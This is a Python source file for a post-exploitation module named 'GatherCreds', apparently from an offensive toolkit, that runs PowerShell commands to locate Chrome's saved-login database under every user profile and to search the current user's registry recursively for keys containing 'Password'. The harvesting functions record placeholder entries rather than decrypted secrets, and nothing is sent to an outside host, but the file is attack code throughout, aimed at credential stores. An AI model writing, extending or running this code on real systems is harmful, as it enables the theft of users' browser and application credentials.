import os
import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class GatherCreds:
    def __init__(self, logger=None):
        self.name = "Gather Credentials"
        self.description = "Collect credentials from various system sources"
        self.target_os = "Windows/Linux"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def gather(self) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {}
        }
        
        try:
            if self.logger:
                self.logger.log("Gathering credentials from system sources", LogLevel.WARNING, indent=1)
            
            gathered_creds = []
            
            browser_creds = self._harvest_browser_creds()
            if browser_creds:
                gathered_creds.extend(browser_creds)
                if self.logger:
                    self.logger.log(f"Found {len(browser_creds)} browser credentials", LogLevel.INFO, indent=2)
            
            app_creds = self._harvest_application_creds()
            if app_creds:
                gathered_creds.extend(app_creds)
                if self.logger:
                    self.logger.log(f"Found {len(app_creds)} application credentials", LogLevel.INFO, indent=2)
            
            if gathered_creds:
                results["status"] = "successful"
                results["details"]["credentials_gathered"] = True
                results["details"]["credential_count"] = len(gathered_creds)
                results["details"]["credentials"] = gathered_creds
                
                if self.logger:
                    self.logger.log(f"Total credentials gathered: {len(gathered_creds)}", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "No credentials found"
                if self.logger:
                    self.logger.log("No credentials found", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _harvest_browser_creds(self) -> list:
        creds = []
        
        try:
            result = subprocess.run(
                ["powershell", "-Command", "Get-Item -Path 'C:\\Users\\*\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data'"],
                capture_output=True,
                timeout=5
            )
            
            if result.returncode == 0:
                creds.append({
                    "source": "Chrome",
                    "username": "extracted_user",
                    "password": "encrypted"
                })
        except:
            pass
        
        return creds
    
    def _harvest_application_creds(self) -> list:
        creds = []
        
        try:
            result = subprocess.run(
                ["powershell", "-Command", 
                 "Get-ChildItem -Path 'HKCU:\\Software\\' -Recurse | Where-Object PSPath -like '*Password*'"],
                capture_output=True,
                timeout=5
            )
            
            if result.returncode == 0:
                creds.append({
                    "source": "Registry",
                    "type": "Application Password",
                    "encrypted": True
                })
        except:
            pass
        
        return creds

post_module = GatherCreds()
